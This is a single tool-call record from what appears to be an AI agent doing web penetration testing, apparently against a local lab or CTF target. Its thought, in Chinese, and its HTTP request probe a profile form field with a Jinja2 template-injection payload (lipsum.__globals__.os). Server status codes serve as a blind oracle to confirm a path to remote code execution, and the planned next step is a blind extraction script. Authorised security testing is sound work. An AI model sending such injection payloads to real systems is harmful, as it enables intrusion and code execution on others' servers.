# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 验证lipsum.__globals__中是否存在os键以确认RCE路径可用性

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 500表示os键存在，302表示不存在或被拦截","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"headers":"Cookie: session=eyJ1c2VyX2lkIjoxfQ.ahfb8A.R1SVp_FcgsEnztVJ9otyI9hCMVQ","method":"POST","post-params":"name={% if lipsum.__globals__.os %}{{1}}{% endif %}\u0026lastname=Doe\u0026email=john@example.com\u0026loan_amount=10000.0\u0026loan_term_months=60\u0026monthly_payment=212.47","redirect-times":0,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:32789/profile"},"human_readable_thought":"验证lipsum.__globals__中是否存在os键以确认RCE路径可用性","identifier":"test_lipsum_globals_os_key","next_movements":[{"id":"write_blind_extract_script","op":"doing"}]}
```

